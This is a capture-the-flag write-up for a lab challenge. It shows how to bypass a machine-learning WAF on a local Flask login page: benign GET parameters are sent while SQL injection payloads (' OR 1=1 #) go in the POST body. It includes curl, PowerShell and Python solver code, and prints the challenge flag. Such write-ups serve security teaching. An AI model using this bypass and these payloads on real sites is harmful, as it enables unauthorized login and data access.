# AI WAF Bypass - CTF Challenge Writeup

## 1. Challenge Description

A Flask web application protected by an AI-based Web Application Firewall (WAF) that uses a Machine Learning classifier to detect and block malicious SQL injection payloads. The challenge provides:

- **Target**: Login page at `http://localhost:10003/`
- **Tech Stack**: Flask + MariaDB + scikit-learn ML model (MultinomialNB)
- **Objective**: Bypass the AI-WAF and exploit SQL injection to retrieve the flag
- **Flag Location**: Displayed after successful authentication (stored in environment variable)

The AI-WAF uses a `CountVectorizer` with custom tokenization and a Naive Bayes classifier trained on SQL injection patterns. It inspects all request parameters via Flask's `request.values.to_dict()` and blocks requests when the model predicts a parameter is malicious (class=1).

## 2. Vulnerabilities Found

### Primary Vulnerability: SQL Injection
The login handler in `app.py` constructs SQL queries using unsafe string concatenation:

```python
query = "SELECT * FROM users WHERE username = '" + username + "' AND password = '" + password + "'"
```

This allows arbitrary SQL injection if the WAF can be bypassed.

### Critical WAF Logic Flaw: Parameter Source Confusion
The AI-WAF implementation has a critical architectural flaw in how it inspects request parameters:

```python
@app.before_request
def ai_waf():
    all_params = request.values.to_dict()  # <-- Vulnerability
    for key, value in all_params.items():
        X_tfidf = vectorizer.transform([value])
        pred = clf.predict(X_tfidf)
        if pred[0] == 1:
            abort(403, description="Blocked by AI-WAF")
```

The WAF uses `request.values.to_dict()`, which in Flask is a `CombinedMultiDict` that merges GET parameters (`request.args`) and POST data (`request.form`). When `.to_dict()` is called on duplicate keys, **it returns only the first occurrence** - which comes from GET parameters.

However, the login route reads parameters directly from the POST body:

```python
username = request.form['username']
password = request.form['password']
```

**Exploit**: Send benign values via GET parameters (which the WAF scans) and malicious SQL injection payloads via POST body (which the application uses). The WAF only sees the benign GET values, while the SQL query executes with the malicious POST values.

## 3. Proof of Concept

### Manual Exploitation

Send a POST request with benign GET parameters and malicious POST data:

```bash
curl -X POST 'http://localhost:10003/?username=guest&password=guest' \
  -d "username=' OR 1=1 #" \
  -d "password=x"
```

**PowerShell**:
```powershell
$uri = "http://127.0.0.1:10003/?username=guest&password=guest"
Invoke-WebRequest -Uri $uri -Method Post -Body @{
  username = "' OR 1=1 #"
  password = "x"
}
```

### Automated Solver

The solver script (`solver.py`) automates the exploitation:

```python
def attempt_dual_source_bypass(url: str, get_safe: dict, post_mal: dict):
    """Bypass WAF via parameter source confusion."""
    r = requests.post(url, params=get_safe, data=post_mal, timeout=10)
    return r.status_code, r.text

# Exploit
get_safe = {"username": "guest", "password": "guest"}
post_mal = {"username": "' OR 1=1 #", "password": "x"}
status, body = attempt_dual_source_bypass(TARGET, get_safe, post_mal)
```

**Run the solver**:
```bash
# Start the challenge environment
docker compose up -d --build

# Execute the solver
python solver.py
```

**Expected Output**:
```
[+] Trying parameter-source smuggling (GET benign + POST malicious)...
    HTTP 200
[+] Success via dual-source! Flag: ACS{1c0becce6fe69aef464675b8afd174378e293c4b}
```

### Flag
```
ACS{1c0becce6fe69aef464675b8afd174378e293c4b}
```

---

**Key Takeaway**: Always validate security controls at the same layer where data is consumed. The mismatch between `request.values.to_dict()` (WAF inspection) and `request.form[...]` (application logic) created a complete bypass of the ML-based WAF.
